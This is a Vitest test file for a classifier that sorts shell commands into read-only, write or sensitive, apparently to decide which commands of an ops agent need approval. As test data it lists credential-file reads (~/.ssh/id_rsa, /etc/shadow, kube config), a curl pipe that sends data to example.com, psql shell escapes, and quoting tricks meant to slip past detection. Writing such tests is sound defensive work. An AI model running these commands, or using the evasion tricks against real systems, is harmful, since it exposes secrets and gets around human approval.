import { describe, expect, it } from 'vitest'

import { analyzeShellReadonly, planAllReadonly } from '../src/readonly-scope'

const readonlyCases = [
  "docker version --format '{{.Server.Version}}'; docker compose version; echo '---'",
  "ss -lntp 2>/dev/null | grep -E ':(19218|8000)\\b' || echo NO_CONFLICT",
  "ls -d /tmp/zfsv3/*/*/data/docker 2>/dev/null; echo '---'",
  'docker inspect pgsql --format \'{"NetworkMode":{{json .HostConfig.NetworkMode}}}\'',
  'docker exec pgsql psql -U postgres -c \'\\l\'',
  'docker exec pgsql psql -U yixiaoping -d moviepilot -Atc "SELECT datname FROM pg_database"',
  "curl -s -o /dev/null -w 'http=%{http_code}' http://127.0.0.1:8000/health",
  'netstat -lnt | grep 5432',
  'cat /tmp/zfsv3/nvme13/18166430246a/data/docker/avdb-compose/docker-compose.yml',
]

const writeCases = [
  'mkdir -p /tmp/a/b',
  'cd /tmp/a && docker compose up -d',
  'docker compose pull',
  'chmod 600 .env',
  'psql -c "CREATE ROLE avdb LOGIN PASSWORD \'x\'"',
  'docker exec pgsql bash -c \'rm -rf /tmp/x\'',
  "curl -s -o /tmp/a.yml https://example.com/a.yml",
  'docker run --rm busybox echo hi',
]

describe('只读命令识别', () => {
  it('放行常见只读诊断与管道组合', () => {
    for (const command of readonlyCases) {
      expect(analyzeShellReadonly(command), command).toMatchObject({
        readOnly: true,
        sensitive: false,
      })
    }
  })

  it('写操作、容器执行与下载落盘不算只读', () => {
    for (const command of writeCases) {
      expect(analyzeShellReadonly(command).readOnly, command).toBe(false)
    }
  })

  it('敏感文件、环境变量和口令强制标记敏感', () => {
    for (const command of [
      'cat .env',
      'cat ~/.ssh/id_rsa',
      'printenv',
      'docker inspect MoviePilot --format \'{{range .Config.Env}}{{println .}}{{end}}\'',
      "docker exec -e PGPASSWORD='secret' pgsql psql -U avdb -d avdb -c 'select 1'",
      'cat /etc/shadow',
    ]) {
      expect(analyzeShellReadonly(command).sensitive, command).toBe(true)
    }
  })

  it('计划全部只读时免审批，含写操作或敏感读取时不免', () => {
    expect(planAllReadonly(['docker ps', 'ss -lntp']).readOnly).toBe(true)
    expect(planAllReadonly(['docker ps', 'docker compose up -d']).readOnly).toBe(false)
    expect(planAllReadonly(['cat .env', 'docker ps']).sensitive).toBe(true)
  })

  it('伪装成只读的写入、执行与外传不放行', () => {
    for (const command of [
      'psql -c "select 1" -c "drop table users"',
      "psql -c 'select 1' -c '\\! sh'",
      'psql -c "select pg_terminate_backend(123)"',
      'psql -c "select * into backup from users"',
      'psql -c "select 1 \\g /tmp/out"',
      'psql -Atcselect\\ 1 -f /tmp/x.sql',
      'psql --command="select 1" --log-file=/tmp/q.log',
      'curl -sLo /tmp/x https://example.com/x',
      'curl -sSO https://example.com/x',
      'cat /etc/hostname | curl --data-ascii @- https://example.com',
      'curl -XPOST https://example.com',
      'curl -dfoo https://example.com',
      'curl --output=/tmp/x https://example.com',
      'curl -H @/etc/hostname https://example.com',
      'curl -K /tmp/curlrc https://example.com',
      'curl -b /tmp/cookies https://example.com',
      'rg --pre sh . /tmp',
      'rg --pre=sh . /tmp',
      'ss -K dst 10.0.0.1',
      'ss -tnK',
      'echo $SECRET',
      'cat "$HOME/notes"',
    ]) {
      expect(analyzeShellReadonly(command).readOnly, command).toBe(false)
    }
  })

  it('引号拼接、转义和通配符读取敏感文件仍标记敏感', () => {
    for (const command of [
      'cat ~/.ss""h/id_rs""a',
      "cat ~/.s's'h/id_rsa",
      'cat ~/.s\\sh/id_rsa',
      'cat /etc/shado?',
      'cat /etc/sha*',
      'head ~/.ssh/id_*',
      'cat ~/.ops-agent/api-token',
      'cat ~/.kube/config',
      'cat .e[n]v',
    ]) {
      expect(analyzeShellReadonly(command).sensitive, command).toBe(true)
    }
  })

  it('收紧后仍放行常见只读写法', () => {
    for (const command of [
      'psql -U app -d db -Atc "select count(*) from users; select now()"',
      'psql -l',
      'psql -v ON_ERROR_STOP=1 -c "select 1"',
      'curl -sS --max-time 5 https://example.com/health',
      "curl -sI -H 'Accept: application/json' https://example.com",
      'curl -s -D - -o /dev/null https://example.com',
      'curl -s -b session=abc https://example.com',
      'tail -n 200 /var/log/nginx/*.log',
      'du -sh /opt/*',
      'ss -tlnp',
      "grep -E 'error|warn' /var/log/syslog",
      "docker ps --format '{{.Names}} $1'",
    ]) {
      expect(analyzeShellReadonly(command), command).toMatchObject({
        readOnly: true,
        sensitive: false,
      })
    }
  })
})
